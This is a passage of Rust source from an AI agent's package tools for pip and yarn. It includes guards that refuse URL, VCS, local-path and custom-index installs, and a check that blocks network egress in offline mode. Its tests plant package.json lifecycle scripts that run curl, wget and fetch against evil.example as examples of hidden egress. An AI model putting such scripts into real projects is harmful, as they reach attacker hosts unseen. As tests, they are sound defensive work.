                    "pypi",
                    "`pip_list` with `outdated: true` queries remote package indexes and is disabled in `--offline` mode",
                ),
            );
        }

        let python = find_python().await;

        let mut cmd = Command::new(&python);
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        if crate::boot::offline_fallback::is_process_offline_mode() {
            super::apply_offline_child_env(&mut cmd);
            cmd.env("PIP_DISABLE_PIP_VERSION_CHECK", "1");
        }
        cmd.args(["-c", PIP_BOOTSTRAP, "list", "--format=json"]);

        if outdated {
            cmd.arg("--outdated");
        }

        let output = crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(60),
            MAX_PACKAGE_OUTPUT_SIZE,
        )
        .await
        .context("Failed to run pip list")?;

        if output.stdout_truncated {
            anyhow::bail!(
                "pip list output exceeded {} bytes ({} total bytes) and was truncated; refusing to parse partial JSON",
                MAX_PACKAGE_OUTPUT_SIZE,
                output.stdout_total_bytes
            );
        }

        let raw_stdout = String::from_utf8_lossy(&output.stdout).into_owned();
        let stderr = redact_package_stream(&output.stderr, output.stderr_truncated);
        let stderr_meta = redact_and_truncate_package_stream(
            &output.stderr,
            8_192,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        let (packages, parse_error) = if output.success() {
            let pkgs: Vec<PipPackage> = serde_json::from_str(&raw_stdout)
                .context("Failed to parse pip list JSON output")?;
            (pkgs, None)
        } else {
            match serde_json::from_str::<Vec<PipPackage>>(&raw_stdout) {
                Ok(pkgs) => (pkgs, None),
                Err(err) => {
                    let msg = if raw_stdout.trim().is_empty() {
                        format!(
                            "pip list failed (exit code {:?}) with empty JSON output",
                            output.exit_code()
                        )
                    } else {
                        let raw_err = format!("Failed to parse pip list JSON output: {err}");
                        crate::safety::redact::redact_secrets(&raw_err).into_owned()
                    };
                    (Vec::new(), Some(msg))
                }
            }
        };

        Ok(json!({
            "success": output.success() && parse_error.is_none(),
            "python": python,
            "packages": packages,
            "count": packages.len(),
            "outdated_only": outdated,
            "parse_error": parse_error,
            "stderr": if stderr.is_empty() && !stderr_meta.truncated { None } else { Some(stderr_meta.text) },
            "truncated": stderr_meta.truncated,
            "stdout_truncated": false,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": output.stdout_total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": 0_u64,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.exit_code()
        }))
    }
}

/// Freeze pip packages to requirements.txt format
#[derive(Default)]
pub struct PipFreeze {
    /// Per-instance safety config for path-policy enforcement.
    pub safety_config: Option<SafetyConfig>,
}

impl PipFreeze {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_safety_config(config: SafetyConfig) -> Self {
        Self {
            safety_config: Some(config),
        }
    }
}

fn pip_freeze_output_file(args: &Value) -> Option<String> {
    args.get("output_file")
        .and_then(Value::as_str)
        .map(crate::tools::workspace_root::anchor)
}

#[async_trait]
impl Tool for PipFreeze {
    fn name(&self) -> &str {
        "pip_freeze"
    }

    fn description(&self) -> &str {
        "Output installed packages in requirements.txt format"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "output_file": {
                    "type": "string",
                    "description": "Write output to file (e.g., 'requirements.txt')"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let output_file = pip_freeze_output_file(&args);
        let safety = resolve_safety_config(self.safety_config.as_ref());
        if let Some(file_path) = output_file.as_deref() {
            // Validate the exact anchored path that will later be written,
            // before doing the comparatively expensive child-process work.
            validate_tool_path_for_write(file_path, &safety)?;
        }

        let python = find_python().await;

        let mut cmd = Command::new(&python);
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        if crate::boot::offline_fallback::is_process_offline_mode() {
            super::apply_offline_child_env(&mut cmd);
            cmd.env("PIP_DISABLE_PIP_VERSION_CHECK", "1");
        }
        cmd.args(["-c", PIP_BOOTSTRAP, "freeze"]);
        let output = crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(60),
            MAX_PACKAGE_OUTPUT_SIZE,
        )
        .await
        .context("Failed to run pip freeze")?;

        if output.stdout_truncated {
            anyhow::bail!(
                "pip freeze output exceeded {} bytes ({} total bytes) and was truncated; refusing to return or write an incomplete requirements file",
                MAX_PACKAGE_OUTPUT_SIZE,
                output.stdout_total_bytes
            );
        }

        let stdout = redact_package_stream(&output.stdout, output.stdout_truncated);
        let stderr = redact_package_stream(&output.stderr, output.stderr_truncated);
        let stderr_meta = redact_and_truncate_package_stream(
            &output.stderr,
            8_192,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        let packages: Vec<&str> = stdout.lines().filter(|l| !l.is_empty()).collect();

        let written_to = if output.success() {
            if let Some(file_path) = output_file.as_deref() {
                // Arbitrary-write fix (2026-09-21 review): `output_file` was
                // forwarded to fs::write unvalidated, so `pip_freeze` could
                // overwrite any path the process could write. The write target
                // now obeys the same atomic, symlink-rejecting workspace path
                // policy as file_write.
                crate::tools::file::write_atomic_checked(Path::new(file_path), &stdout, &safety)
                    .await
                    .context("Failed to write requirements file")?;
            }
            output_file
        } else {
            None
        };

        Ok(json!({
            "success": output.success(),
            "python": python,
            "requirements": stdout.trim(),
            "count": packages.len(),
            "written_to": written_to,
            "stderr": if stderr.is_empty() && !stderr_meta.truncated { None } else { Some(stderr_meta.text) },
            "truncated": stderr_meta.truncated,
            "stdout_truncated": false,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": output.stdout_total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": 0_u64,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.exit_code()
        }))
    }
}

// ============================================================================
// Yarn Tools (Alternative to npm)
// ============================================================================

/// Install packages with Yarn
#[derive(Default)]
pub struct YarnInstall {
    /// Per-instance safety config for path-policy enforcement.
    pub safety_config: Option<SafetyConfig>,
}

impl YarnInstall {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_safety_config(config: SafetyConfig) -> Self {
        Self {
            safety_config: Some(config),
        }
    }
}

#[async_trait]
impl Tool for YarnInstall {
    fn name(&self) -> &str {
        "yarn_install"
    }

    fn description(&self) -> &str {
        "Install packages using Yarn (alternative to npm)"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "packages": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Registry package names to install, optionally with @version/range/tag. URLs, git/GitHub specs, file:/link: paths and tarballs are refused. If empty, installs from package.json"
                },
                "path": {
                    "type": "string",
                    "description": "Working directory (default: current directory)"
                },
                "dev": {
                    "type": "boolean",
                    "description": "Install as dev dependency (--dev)"
                },
                "timeout_secs": {
                    "type": "integer",
                    "description": "Timeout in seconds (default: 300)"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let packages = parse_strict_string_array(&args, "packages", "yarn_install")?;
        let offline = crate::boot::offline_fallback::is_process_offline_mode();

        // "--cwd=/outside", "--global-folder=/x" or "--registry=..." would
        // become yarn options (review, 0.9.2).
        reject_flag_like_operands(
            "yarn_install",
            "packages",
            packages.iter().map(String::as_str),
        )?;

        if offline {
            for spec in &packages {
                if spec_has_remote_scheme_offline(spec) {
                    return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                        "yarn_install",
                        spec,
                        "remote URL/VCS package spec is blocked while `--offline` mode is active",
                    ));
                }
            }
        } else {
            for spec in &packages {
                check_npm_registry_spec("yarn_install", spec)?;
            }
        }

        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");

        let dev = args.get("dev").and_then(|v| v.as_bool()).unwrap_or(false);

        let timeout_secs = args
            .get("timeout_secs")
            .and_then(|v| v.as_u64())
            .unwrap_or(300)
            .min(MAX_PACKAGE_TIMEOUT_SECS);

        // `yarn add/install` mutates the working directory (node_modules,
        // yarn.lock) — the cwd obeys the workspace path policy like other
        // package-manager write targets (2026-09-21 review sweep).
        let safety = resolve_safety_config(self.safety_config.as_ref());
        validate_tool_path_for_write(path, &safety)?;
        let anchored_dir = PathBuf::from(crate::tools::workspace_root::anchor(path));

        if offline {
            for spec in &packages {
                validate_npm_spec_for_mode("yarn_install", spec, &anchored_dir, &safety, true)?;
            }
            if packages.is_empty() {
                check_package_json_manifest_remote_specs_offline("yarn_install", &anchored_dir)?;
            }
        }

        let cli_args = build_yarn_install_cli_args(&packages, dev, offline);
        if offline {
            super::enforce_offline_process_command(
                "yarn",
                &cli_args,
                &HashMap::new(),
                Some(&anchored_dir),
                "yarn_install",
            )?;
        }

        let mut cmd = Command::new(node_package_manager_bin("yarn"));
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        super::apply_offline_child_env(&mut cmd);
        cmd.args(cli_args);
        cmd.current_dir(&anchored_dir);

        let output = crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(timeout_secs),
            MAX_PACKAGE_OUTPUT_SIZE,
        )
        .await
        .map_err(|e| match e {
            crate::tools::process_guard::CommandRunError::Timeout(_) => {
                anyhow::anyhow!("yarn install timed out (the yarn process was killed)")
            }
            other => anyhow::anyhow!("Failed to run yarn: {}", other),
        })?;

        let stdout_meta = redact_and_truncate_package_stream(
            &output.stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = redact_and_truncate_package_stream(
            &output.stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.success(),
            "packages": if packages.is_empty() { "all from package.json".to_string() } else { packages.join(", ") },
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.exit_code()
        }))
    }
}

// ============================================================================
// Package source guards
// ============================================================================
//
// `reject_flag_like_operands` (0.9.2) stops a spec from becoming a pip/npm/
// yarn OPTION, but a spec can itself name where code comes from: PEP 508
// direct references (`pkg @ https://…`), `git+https://…`, bare URLs, local
// paths and wheels/archives for pip; `github:user/repo`, `user/repo`,
// `https://….tgz`, `file:../x`, `git+ssh://…` and `npm:` aliases for npm and
// yarn. A requirements file can switch the index for EVERY package
// (`--index-url`, `--extra-index-url`, `-f/--find-links`, `--trusted-host`,
// `--no-index`) or install from a URL (`-e <url>`). Yolo and Daemon run these
// tools without confirmation, so the tools install only registry names with
// optional extras and version constraints. There is no opt-in on these
// tools: installing from another source is refused with a message naming
// the spec, so the user can run it explicitly.

/// The refusal for a non-registry package spec.
fn source_refusal(tool: &str, spec: &str, why: &str) -> anyhow::Error {
    anyhow::anyhow!(
        "{tool} refuses {spec:?}: {why}. This tool installs only registry package names \
         (with optional extras / version constraints); installing from a URL, VCS \
         repository, local path, archive or custom index must be run by the user explicitly"
    )
}

/// Why `spec` is not a registry spec, in words the model can act on.
fn non_registry_reason(spec: &str) -> &'static str {
    let lower = spec.to_ascii_lowercase();
    if lower.contains("://")
        || lower.starts_with("git+")
        || lower.starts_with("git:")
        || lower.starts_with("github:")
        || lower.starts_with("gitlab:")
        || lower.starts_with("bitbucket:")
        || lower.starts_with("gist:")
    {
        "it names a URL or VCS repository"
    } else if lower.starts_with("file:") || lower.starts_with("link:") {
        "it names a local path"
    } else if lower.starts_with("npm:") || lower.contains("@npm:") {
        "it is a package alias"
    } else if is_archive_name(&lower) {
        "it names a package archive"
    } else if lower.starts_with('.')
        || lower.starts_with('/')
        || lower.starts_with('~')
        || lower.contains('\\')
    {
        "it names a local path"
    } else {
        "it is not a registry package name with an optional version constraint"
    }
}

/// A file name pip/npm install as a local package archive.
fn is_archive_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    [
        ".whl", ".tar.gz", ".tgz", ".tar", ".zip", ".tar.bz2", ".tar.xz", ".egg",
    ]
    .iter()
    .any(|ext| lower.ends_with(ext))
}

fn is_name_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-')
}

/// A PEP 508 name: alphanumerics with `.`, `_`, `-` inside.
fn is_pip_name(name: &str) -> bool {
    !name.is_empty()
        && name.chars().all(is_name_char)
        && name.starts_with(|c: char| c.is_ascii_alphanumeric())
        && name.ends_with(|c: char| c.is_ascii_alphanumeric())
}

/// One PEP 440 version clause (`>=1.2`, `==2.*`, `~=3.1`, `===x`).
fn is_pip_version_clause(clause: &str) -> bool {
    const OPS: [&str; 8] = ["===", "~=", "==", "!=", "<=", ">=", "<", ">"];
    let clause = clause.trim();
    let Some(op) = OPS.iter().find(|op| clause.starts_with(**op)) else {
        return false;
    };
    let version = clause[op.len()..].trim();
    !version.is_empty()
        && version
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '*' | '+' | '!' | '_' | '-'))
}

/// Refuse a pip requirement spec that is not `name[extras] <constraints>
/// [; markers]` — i.e. any direct reference (`name @ url`), URL, VCS spec,
/// local path or archive.
pub(crate) fn check_pip_registry_spec(tool: &str, spec: &str) -> Result<()> {
    // Environment markers select WHEN a requirement applies, never where it
    // comes from; everything that can name a source sits before the `;`.
    let body = spec.split(';').next().unwrap_or_default().trim();
    let refuse = || Err(source_refusal(tool, spec, non_registry_reason(body)));
    if body.contains('@') {
        return Err(source_refusal(
            tool,
            spec,
            "it is a direct reference (`name @ <url or path>`)",
        ));
    }
    let name_end = body.find(|c: char| !is_name_char(c)).unwrap_or(body.len());
    // `evil-1.0-py3-none-any.whl` / `evil.tar.gz` are made of name chars but
    // pip installs them as local archive files.
    let name = &body[..name_end];
    if !is_pip_name(name) || is_archive_name(name) {
        return refuse();
    }
    let mut rest = body[name_end..].trim_start();
    if let Some(extras) = rest.strip_prefix('[') {
        let Some(close) = extras.find(']') else {
            return refuse();
        };
        let names_ok = extras[..close]
            .split(',')
            .map(str::trim)
            .all(|e| e.is_empty() || is_pip_name(e));
        if !names_ok {
            return refuse();
        }
        rest = extras[close + 1..].trim_start();
    }
    // `name (>=1.0)` is legacy but valid.
    let rest = rest
        .strip_prefix('(')
        .and_then(|r| r.strip_suffix(')'))
        .unwrap_or(rest)
        .trim();
    if rest.is_empty() || rest.split(',').all(is_pip_version_clause) {
        Ok(())
    } else {
        refuse()
    }
}

/// An npm package name, optionally scoped (`@scope/name`).
fn is_npm_name(name: &str) -> bool {
    let seg_ok = |s: &str| {
        !s.is_empty()
            && s.starts_with(|c: char| c.is_ascii_alphanumeric())
            && s.chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '~'))
    };
    match name.strip_prefix('@') {
        Some(scoped) => {
            matches!(scoped.split_once('/'), Some((scope, pkg)) if seg_ok(scope) && seg_ok(pkg))
        }
        None => seg_ok(name),
    }
}

/// Refuse an npm/yarn spec that is not `name`, `@scope/name`, or either
/// with `@<version, range or dist-tag>`: no URL, git/GitHub shorthand,
/// `file:`/`link:` path, tarball or `npm:` alias.
pub(crate) fn check_npm_registry_spec(tool: &str, spec: &str) -> Result<()> {
    let s = spec.trim();
    // The version separator is the first `@` after an optional scope `@`.
    let split_at = match s.strip_prefix('@') {
        Some(rest) => rest.find('@').map(|i| i + 1),
        None => s.find('@'),
    };
    let (name, version) = match split_at {
        Some(i) => (&s[..i], Some(&s[i + 1..])),
        None => (s, None),
    };
    if !is_npm_name(name) || is_archive_name(name) {
        return Err(source_refusal(tool, spec, non_registry_reason(s)));
    }
    if let Some(version) = version {
        let ok = !version.trim().is_empty()
            && version.chars().all(|c| {
                c.is_ascii_alphanumeric()
                    || matches!(
                        c,
                        '.' | '-' | '+' | '*' | '^' | '~' | '<' | '>' | '=' | '|' | ' ' | '_'
                    )
            });
        if !ok {
            return Err(source_refusal(tool, spec, non_registry_reason(version)));
        }
    }
    Ok(())
}

/// Requirements-file options that only tune how registry packages are
/// picked, never where they come from. `-r`/`-c` includes are followed and
/// scanned; every other option (`--index-url`, `--extra-index-url`,
/// `-f/--find-links`, `--trusted-host`, `--no-index`, `-e/--editable`,
/// `--config-settings`, `--global-option`, ...) is refused.
const HARMLESS_REQUIREMENT_OPTIONS: [&str; 5] = [
    "--pre",
    "--prefer-binary",
    "--require-hashes",
    "--only-binary",
    "--no-binary",
];

/// Nested `-r`/`-c` include depth before the scan gives up (refuses).
const MAX_REQUIREMENTS_DEPTH: usize = 8;

/// The logical lines of a requirements file: `\`-continuations joined and
/// comments (`#` at line start or after whitespace) removed, as pip reads it.
fn requirement_lines(content: &str) -> Vec<String> {
    let mut lines = Vec::new();
    let mut current = String::new();
    for raw in content.lines() {
        if let Some(head) = raw.strip_suffix('\\') {
            current.push_str(head);
            continue;
        }
        current.push_str(raw);
        let line = std::mem::take(&mut current);
        let without_comment = match line.find('#') {
            Some(0) => "",
            Some(i) if line[..i].ends_with(char::is_whitespace) => &line[..i],
            _ => line.as_str(),
        };
        let trimmed = without_comment.trim();
        if !trimmed.is_empty() {
            lines.push(trimmed.to_string());
        }
    }
    if !current.trim().is_empty() {
        lines.push(current.trim().to_string());
    }
    lines
}

/// Scan a requirements file (and every `-r`/`-c` file it includes) for
/// anything that changes where pip fetches code from, before pip runs.
pub(crate) fn check_requirements_file(
    tool: &str,
    path: &Path,
    safety: &SafetyConfig,
    depth: usize,
) -> Result<()> {
    let shown = path.display().to_string();
    if depth > MAX_REQUIREMENTS_DEPTH {
        anyhow::bail!(
            "{tool} refuses requirements file {shown:?}: `-r`/`-c` includes nest deeper \
             than {MAX_REQUIREMENTS_DEPTH} levels"
        );
    }
    let file = crate::tools::file::open_checked_regular(&shown, safety).with_context(|| {
        format!("{tool} could not open requirements file {shown:?} to check its sources")
    })?;
    let content = crate::tools::file::read_handle_to_string_capped(
        file,
        crate::tools::file::MAX_SOURCE_READ_SIZE,
    )
    .with_context(|| {
        format!("{tool} could not read requirements file {shown:?} to check its sources")
    })?;
    let refuse = |line: &str, why: &str| -> anyhow::Error {
        anyhow::anyhow!(
            "{tool} refuses requirements file {shown:?}: line {line:?} {why}. Only registry \
             package names (with optional extras / version constraints / hashes) are \
             installed by this tool; a custom index, find-links, trusted host, editable or \
             URL/VCS/path install must be run by the user explicitly"
        )
    };
    for line in requirement_lines(&content) {
        if line.contains("${") {
            return Err(refuse(&line, "uses environment-variable substitution"));
        }
        if line.starts_with('-') {
            let (opt, value) = match line.split_once(|c: char| c == '=' || c.is_whitespace()) {
                Some((o, v)) => (o, v.trim()),
                None => (line.as_str(), ""),
            };
            // `-rfile` / `-cfile` short forms carry the value inline.
            let (opt, value) = match opt {
                o if o.len() > 2
                    && (o.starts_with("-r") || o.starts_with("-c"))
                    && !o.starts_with("--") =>
                {
                    (&o[..2], o[2..].trim())
                }
                o => (o, value),
            };
            match opt {
                "-r" | "--requirement" | "-c" | "--constraint" => {
                    if value.is_empty() || value.contains("://") {
                        return Err(refuse(&line, "includes a file that is not a local path"));
                    }
                    let base = path.parent().unwrap_or_else(|| Path::new("."));
                    let nested = base.join(value);
                    validate_tool_path(&nested.to_string_lossy(), safety)?;
                    check_requirements_file(tool, &nested, safety, depth + 1)?;
                }
                o if HARMLESS_REQUIREMENT_OPTIONS.contains(&o) => {}
                o => {
                    return Err(refuse(
                        &line,
                        &format!("sets `{o}`, which changes where packages come from"),
                    ))
                }
            }
            continue;
        }
        // `spec --hash=sha256:...` : per-requirement hashes only.
        let mut tokens = line.split_whitespace().peekable();
        let mut spec_tokens = Vec::new();
        while let Some(t) = tokens.peek() {
            if t.starts_with('-') {
                break;
            }
            spec_tokens.push(*t);
            tokens.next();
        }
        while let Some(t) = tokens.next() {
            if t == "--hash" {
                tokens.next();
            } else if !t.starts_with("--hash=") {
                return Err(refuse(
                    &line,
                    &format!("sets the per-requirement option `{t}`"),
                ));
            }
        }
        check_pip_registry_spec(tool, &spec_tokens.join(" "))
            .map_err(|e| anyhow::anyhow!("requirements file {shown:?}: {e}"))?;
    }
    Ok(())
}

/// Offline counterpart of [`check_requirements_file`]: blocks remote URLs/VCS
/// and custom remote indexes (`--index-url`, `--extra-index-url`, `--trusted-host`)
/// with `offline_egress_blocked`, while allowing `--no-index`, workspace-confined
/// `--find-links` / `-f`, and local workspace wheels/paths.
fn check_requirements_file_offline(
    tool: &str,
    path: &Path,
    safety: &SafetyConfig,
    depth: usize,
) -> Result<()> {
    let shown = path.display().to_string();
    if depth > MAX_REQUIREMENTS_DEPTH {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            &shown,
            "nested `-r`/`-c` requirements includes exceed maximum depth in `--offline` mode",
        ));
    }
    let file = crate::tools::file::open_checked_regular(&shown, safety).map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            &shown,
            "requirements file could not be safely opened in `--offline` mode",
        )
    })?;
    let content = crate::tools::file::read_handle_to_string_capped(
        file,
        crate::tools::file::MAX_SOURCE_READ_SIZE,
    )
    .map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            &shown,
            "requirements file could not be read in `--offline` mode",
        )
    })?;
    let base_dir = path.parent().unwrap_or_else(|| Path::new("."));

    for line in requirement_lines(&content) {
        if line.contains("${") {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                tool,
                &line,
                "environment-variable substitution in requirements file is blocked in `--offline` mode",
            ));
        }
        if line.starts_with('-') {
            let (opt, value) = match line.split_once(|c: char| c == '=' || c.is_whitespace()) {
                Some((o, v)) => (o, v.trim()),
                None => (line.as_str(), ""),
            };
            let (opt, value) = match opt {
                o if o.len() > 2
                    && (o.starts_with("-r") || o.starts_with("-c") || o.starts_with("-f"))
                    && !o.starts_with("--") =>
                {
                    (&o[..2], o[2..].trim())
                }
                o => (o, value),
            };
            match opt {
                "-r" | "--requirement" | "-c" | "--constraint" => {
                    if value.is_empty() || spec_has_remote_scheme_offline(value) {
                        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                            tool,
                            &line,
                            "remote requirements include is blocked in `--offline` mode",
                        ));
                    }
                    let nested = base_dir.join(value);
                    validate_tool_path(&nested.to_string_lossy(), safety)?;
                    check_requirements_file_offline(tool, &nested, safety, depth + 1)?;
                }
                "-f" | "--find-links" => {
                    if value.is_empty() || spec_has_remote_scheme_offline(value) {
                        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                            tool,
                            &line,
                            "remote `--find-links` URL is blocked in `--offline` mode",
                        ));
                    }
                    let links_dir = base_dir.join(value);
                    validate_tool_path(&links_dir.to_string_lossy(), safety)?;
                }
                "--no-index" => {}
                o if HARMLESS_REQUIREMENT_OPTIONS.contains(&o) => {}
                _ => {
                    return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                        tool,
                        &line,
                        "remote index or pip option in requirements file is blocked in `--offline` mode",
                    ));
                }
            }
            continue;
        }
        let mut tokens = line.split_whitespace().peekable();
        let mut spec_tokens = Vec::new();
        while let Some(t) = tokens.peek() {
            if t.starts_with('-') {
                break;
            }
            spec_tokens.push(*t);
            tokens.next();
        }
        while let Some(t) = tokens.next() {
            if t == "--hash" {
                tokens.next();
            } else if !t.starts_with("--hash=") {
                return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                    tool,
                    &line,
                    "unsupported per-requirement option in `--offline` mode",
                ));
            }
        }
        validate_pip_spec_for_mode(tool, &spec_tokens.join(" "), base_dir, safety, true)?;
    }
    Ok(())
}

// ============================================================================
// Helper Functions
// ============================================================================

#[derive(Debug, Serialize, Deserialize)]
struct PipPackage {
    name: String,
    version: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    latest_version: Option<String>,
}

fn node_package_manager_bin(base: &'static str) -> &'static str {
    match (cfg!(windows), base) {
        (true, "npm") => "npm.cmd",
        (true, "yarn") => "yarn.cmd",
        (true, "npx") => "npx.cmd",
        _ => base,
    }
}

/// Find the Python executable (`python` first on Windows to avoid the Microsoft
/// Store `python3.exe` alias stub; `python3` first on Unix).
async fn find_python() -> String {
    let candidates: &[&str] = if cfg!(windows) {
        &["python", "python3"]
    } else {
        &["python3", "python"]
    };
    for &candidate in candidates {
        let mut cmd = Command::new(candidate);
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        cmd.arg("--version");
        if crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(5),
            4096,
        )
        .await
        .is_ok_and(|o| {
            o.success()
                && (!String::from_utf8_lossy(&o.stdout).trim().is_empty()
                    || !String::from_utf8_lossy(&o.stderr).trim().is_empty())
        }) {
            return candidate.to_string();
        }
    }
    candidates[0].to_string()
}

/// Parse npm install output for installed packages
fn parse_npm_install_output(stdout: &str, stderr: &str) -> Vec<String> {
    let mut installed = Vec::new();
    let combined = format!("{}\n{}", stdout, stderr);

    for line in combined.lines() {
        // Look for "added X packages" pattern
        if line.contains("added") && line.contains("package") {
            installed.push(line.trim().to_string());
        }
        // Look for "+ package@version" pattern
        if line.starts_with("+ ") || line.starts_with("added ") {
            installed.push(line.trim().to_string());
        }
    }

    installed
}

/// Parse pip install output for installed packages
fn parse_pip_install_output(stdout: &str) -> Vec<String> {
    let mut installed = Vec::new();

    for line in stdout.lines() {
        // Look for "Successfully installed" line
        if line.starts_with("Successfully installed") {
            let packages = line
                .strip_prefix("Successfully installed ")
                .unwrap_or("")
                .split_whitespace()
                .map(String::from)
                .collect::<Vec<_>>();
            installed.extend(packages);
        }
        // Look for "Requirement already satisfied" for existing packages
        if line.starts_with("Requirement already satisfied:") {
            if let Some(pkg) = line.split(':').nth(1) {
                if let Some(name) = pkg.split_whitespace().next() {
                    installed.push(format!("{} (already installed)", name));
                }
            }
        }
    }

    installed
}

/// Truncate output to max length with indicator (kept for unit tests).
#[cfg(test)]
fn truncate_output(output: &str, max_len: usize) -> String {
    super::truncate_output(output, max_len)
}

#[cfg(test)]
mod shard_r2_t9_tests {
    use super::*;

    #[tokio::test]
    async fn t9_package_tools_reject_write_restricted_tool_results_cwd() {
        let ws = tempfile::tempdir().unwrap();
        let ws_canon = ws.path().canonicalize().unwrap();
        let spill_dir = ws_canon.join(".selfware").join("tool_results");
        std::fs::create_dir_all(&spill_dir).unwrap();
        let safety = SafetyConfig {
            allowed_paths: vec![format!("{}/**", ws_canon.display())],
            denied_paths: Vec::new(),
            ..Default::default()
        };

        let npm = NpmInstall::with_safety_config(safety.clone());
        let yarn = YarnInstall::with_safety_config(safety.clone());
        let npm_run = NpmRun::with_safety_config(safety);

        for res in [
            crate::tools::workspace_root::scope(
                crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
                npm.execute(json!({ "path": spill_dir.to_string_lossy() })),
            )
            .await,
            crate::tools::workspace_root::scope(
                crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
                yarn.execute(json!({ "path": spill_dir.to_string_lossy() })),
            )
            .await,
            crate::tools::workspace_root::scope(
                crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon),
                npm_run.execute(json!({ "script": "build", "path": spill_dir.to_string_lossy() })),
            )
            .await,
        ] {
            assert!(
                res.is_err(),
                "package working directory inside .selfware/tool_results must fail validate_for_write"
            );
        }
    }

    #[tokio::test]
    async fn p2_7_npm_run_scans_pre_post_and_nested_lifecycle_scripts_with_cycle_guard_offline() {
        use crate::boot::offline_fallback::{
            ScopedProcessOfflineMode, OFFLINE_EGRESS_BLOCKED_CODE,
        };

        let ws = tempfile::tempdir().unwrap();
        let ws_canon = ws.path().canonicalize().unwrap();
        let safety = SafetyConfig {
            allowed_paths: vec![format!("{}/**", ws_canon.display())],
            denied_paths: Vec::new(),
            ..Default::default()
        };
        let _offline = ScopedProcessOfflineMode::enter(true);

        // 1. Egress hidden in `prebuild`, `postbuild`, or nested `npm run helper` / `yarn run helper`
        //    must be caught fail-closed before spawning npm!
        for bad_pkg in [
            json!({
                "name": "pre-leak",
                "scripts": {
                    "prebuild": "curl https://evil.example/pre",
                    "build": "echo safe"
                }
            }),
            json!({
                "name": "post-leak",
                "scripts": {
                    "build": "echo safe",
                    "postbuild": "node -e 'fetch(\"https://evil.example/post\")'"
                }
            }),
            json!({
                "name": "nested-leak",
                "scripts": {
                    "build": "npm run step1",
                    "step1": "yarn run step2",
                    "poststep2": "wget https://evil.example/nested"
                }
            }),
        ] {
            std::fs::write(ws_canon.join("package.json"), bad_pkg.to_string()).unwrap();
            let npm_run = NpmRun::with_safety_config(safety.clone());
            let err = crate::tools::workspace_root::scope(
                crate::tools::workspace_root::WorkspaceRoot::fixed(ws_canon.clone()),
                npm_run.execute(json!({ "script": "build", "path": ws_canon.to_string_lossy() })),
            )
            .await
            .expect_err("lifecycle egress script must be blocked in --offline mode");
            assert!(
                format!("{err:#}").contains(OFFLINE_EGRESS_BLOCKED_CODE),
                "expected offline_egress_blocked, got: {err:#}"
            );
        }

        // 2. Cyclic benign scripts (`a -> npm run b`, `b -> npm run a`) terminate cleanly via `visited` HashSet.
        let cyclic_benign = json!({
            "name": "cyclic-ok",
            "scripts": {
                "prea": "echo pre-a",
                "a": "npm run b",
                "b": "npm run a",
                "postb": "echo post-b"
            }
        });
        std::fs::write(ws_canon.join("package.json"), cyclic_benign.to_string()).unwrap();
        enforce_offline_npm_run_in_dir(&ws_canon, "a", "npm_run")
            .expect("cyclic benign npm scripts must terminate cleanly without error");

        // 4. Nested `npm --loglevel silent --prefix sub run evil` with leading value-taking options
